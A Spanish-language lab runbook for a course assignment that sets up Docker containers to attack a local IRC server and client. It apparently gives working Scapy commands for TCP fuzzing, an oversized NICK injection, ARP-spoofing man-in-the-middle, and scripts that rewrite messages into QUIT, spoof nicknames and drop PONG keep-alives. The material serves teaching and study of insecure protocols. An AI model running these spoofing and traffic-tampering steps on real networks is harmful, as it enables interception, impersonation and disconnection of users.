# RUNBOOK - Tarea 3: inyección y modificación de tráfico IRC (full Scapy)

Laboratorio heredado de la Tarea 2:
- Red bridge `red-irc` -> `172.20.0.0/24`
- Servidor miniircd: `172.20.0.10:6667` (contenedor `irc-servidor`)
- Cliente irssi:     `172.20.0.20`      (contenedor `irc-cliente1`)
- **Nuevo** atacante Scapy: `172.20.0.30` (contenedor `atacante`)

Archivos del laboratorio (deben estar en la misma carpeta):
- `Dockerfile.scapy` — imagen del atacante.
- `mod_privmsg.py`, `mod_nick.py`, `mod_pong.py` — una modificación por archivo.
- (opcional) `mods_irc.py` — las 3 modificaciones en un solo script con argumento.

---

## Paso 1 - Levantar el laboratorio de la Tarea 2
Servidor y cliente arriba en la red `red-irc`, con el cliente conectado al
canal (como en la Tarea 2). El cliente se conecta normal al servidor; no sabe
que existe el atacante.

## Paso 2 - Construir y levantar el atacante
Con el `Dockerfile.scapy` y los scripts `.py` en la misma carpeta:
```bash
docker build -t scapy-mitm -f Dockerfile.scapy .

docker run -it --rm --name atacante --network red-irc --ip 172.20.0.30 \
    --cap-add=NET_ADMIN --cap-add=NET_RAW \
    --sysctl net.ipv4.ip_forward=0 \
    scapy-mitm bash
```
Quedas en la shell del contenedor (prompt `root@...:/opt#`). = Terminal T4.

> `--sysctl net.ipv4.ip_forward=0`: desactiva el reenvío automático del kernel
> DESDE EL ARRANQUE. Es obligatorio para las modificaciones: si queda en 1, el
> kernel reenvía el paquete original en paralelo a tu script y la modificación
> no pega (duplicados / retransmisiones). No se puede cambiar luego con `echo`
> porque `/proc/sys` es de solo lectura en el contenedor; por eso va aquí.
> Verifica dentro con: `cat /proc/sys/net/ipv4/ip_forward` (debe decir 0).

donde -it: Combina dos opciones (-i de interactivo y -t de terminal) que te permiten escribir comandos dentro del contenedor como si estuvieras en una consola normal.

--rm: Elimina el contenedor automáticamente en cuanto salgas de él, evitando que quede ocupando espacio en tu sistema.

--cap-add=NET_ADMIN: Otorga privilegios de administrador de red al contenedor, permitiendo modificar tablas de enrutamiento, interfaces y configuraciones de red.

--cap-add=NET_RAW: Permite que el contenedor cree y envíe paquetes de red crudos (raw sockets), un requisito indispensable para herramientas como Scapy que fabrican o falsifican paquetes.

scapy-mitm: Es el nombre de la imagen de Docker base que contiene Python, Scapy y las herramientas necesarias para el laboratorio.

bash: Es el programa que se ejecutará al iniciar el contenedor, abriendo directamente una terminal Bash para que empieces a trabajar.

## Paso 3 - Terminales de trabajo
Necesitas 4 terminales. OJO: el contenedor atacante es UNO SOLO.
- **T4** es la que ya abriste con `docker run` en el Paso 2.
- Para abrir MÁS terminales dentro del MISMO atacante (T3), usa `docker exec`,
  **NO** otro `docker run`. Un segundo `run` crea un contenedor DISTINTO (otra
  red, otro tráfico) y por eso el sniff no vería nada de lo que pasa en el otro.

- **T1** logs servidor:  `docker logs -f irc-servidor`
- **T2** cliente irssi:  la sesión donde escribes como usuario
- **T4** atacante #1:     la que abriste con `docker run` (Paso 2)
- **T3** atacante #2:     `docker exec -it atacante bash`   <- entra al MISMO contenedor

> Regla: `docker run` se usa UNA vez (crea el atacante). Cada terminal extra en
> ese atacante se abre con `docker exec -it atacante bash`.

---

## Paso 4 - Las 2 INYECCIONES de fuzzing (T4)
No requieren estar en medio: solo fabricamos y mandamos paquetes.
```bash
scapy
```
```python
# Inyección 1: campos TCP aleatorios con el fuzz() integrado
>>> send(IP(dst="172.20.0.10")/fuzz(TCP(dport=6667)), count=20)

# Inyección 2: comando IRC fuera del límite de 512 bytes del RFC 1459
>>> send(IP(dst="172.20.0.10")/TCP(dport=6667,flags="PA")/Raw(b"NICK "+b"A"*2000+b"\r\n"))
```
Observa en T1 cómo reacciona el servidor. Luego `exit()`.

---

## Paso 5 - Ponerse en medio (T3) - ARP spoofing
Solo se necesita para las modificaciones (alterar tráfico en vivo).
El `ip_forward` ya quedó en 0 desde el `docker run` (Paso 2); confírmalo:
```bash
cat /proc/sys/net/ipv4/ip_forward   # debe decir 0
scapy
```
```python
>>> arp_mitm("172.20.0.20", "172.20.0.10")   # MITM bidireccional, restaura al salir
```
Déjalo corriendo. Si no existe `arp_mitm`: `help(arpcachepoison)`.

## Paso 6 - Las 3 MODIFICACIONES (T4)
Abre la consola de Scapy y define UNA vez las variables del laboratorio:
```bash
scapy
```
```python
>>> cli, srv = "172.20.0.20", "172.20.0.10"
>>> mc, ms = getmacbyip(cli), getmacbyip(srv)
>>> yo = get_if_hwaddr(conf.iface)
```
Luego carga UNA modificación a la vez. Cada archivo arranca su propio `sniff`,
así que al cargarlo empieza a interceptar. Cortas con Ctrl+C y pasas a la otra.

**MOD 1 - PRIVMSG -> QUIT** (el servidor desconecta al cliente)
```python
>>> exec(open("mod_privmsg.py").read())
```
En T2: manda un mensaje cualquiera al canal.

**MOD 2 - NICK -> apodo falso** (suplantación de apodo)
```python
>>> exec(open("mod_nick.py").read())
```
En T2: escribe `/nick <lo que sea>`. Intercepta CUALQUIER nick (no uno fijo) y
lo cambia por `intruso...` ajustado al mismo largo del que escribiste.

**MOD 3 - bloquear PONG** (ping timeout -> cierre de sesión)
```python
>>> exec(open("mod_pong.py").read())
```
En T2: espera el keep-alive (o el script lo captura cuando pase).

En T4, MOD1 y MOD2 imprimen `ORIG:` y `-> MOD:`; MOD3 imprime `BLOQUEADO:`.

> Alternativa todo-en-uno: en vez de los tres archivos puedes usar
> `python3 /opt/mods_irc.py privmsg` (o `nick` / `pong`), que hace lo mismo
> sin tener que definir las variables a mano.

---

## Paso 7 - Evidencia

### 7a. Ver el sniff desde la consola de Scapy (en T3 o T4)
Capturar unos paquetes y mirarlos en texto, sin salir de Scapy:
```python
>>> pkts = sniff(iface="eth0", filter="tcp port 6667", count=20)

>>> pkts.summary()     # una linea por paquete (como la lista de Wireshark)
>>> pkts[0].show()     # desglose campo por campo (panel de detalle)
>>> hexdump(pkts[0])   # vista en hexadecimal (panel de bytes)
>>> pkts.nsummary()    # lista numerada, util para elegir un paquete
```
Para ver solo los que tienen carga IRC (payload de texto):
```python
>>> for p in pkts:
...     if p.haslayer(Raw):
...         print(p[Raw].load)
```

### 7b. Guardar la captura y abrirla en Wireshark
```python
>>> wrpcap("evidencia_tarea3.pcap", pkts)
```
Y en paralelo, Wireshark sobre la interfaz `br-irc` con el filtro de la Tarea 2
para las figuras del informe:
```
irc || tcp.port == 6667
```

## Paso 8 - Cerrar
- Ctrl+C en la modificación activa (T4).
- Ctrl+C en el `arp_mitm` (T3): restaura las tablas ARP solo.

---

## Fundamentación para el informe (por modificación)
- **MOD 1:** IRC va en texto plano sin control de integridad; al sustituir el
  comando por `QUIT` conservando el largo, el servidor interpreta que el
  cliente cierra sesión y destruye su estado sin que el cliente lo pidiera.
- **MOD 2:** el campo `NICK` identifica al usuario; alterarlo en tránsito hace
  que el resto del canal vea un apodo no elegido por el emisor (suplantación).
  El apodo falso se ajusta al largo del original, así que a veces queda cortado
  (ej. `intru`): es consecuencia de mantener el largo en bytes para no romper TCP.
- **MOD 3:** `PING/PONG` es el keep-alive; si el `PONG` no llega, el extremo
  supera su tiempo de espera y cierra la conexión por inactividad aparente.
- Si algún efecto NO aparece, formular hipótesis (lo pide la tarea): que
  miniircd no implemente ese timeout, que el reemplazo altere el parseo del
  comando, o que irssi reintente la conexión.
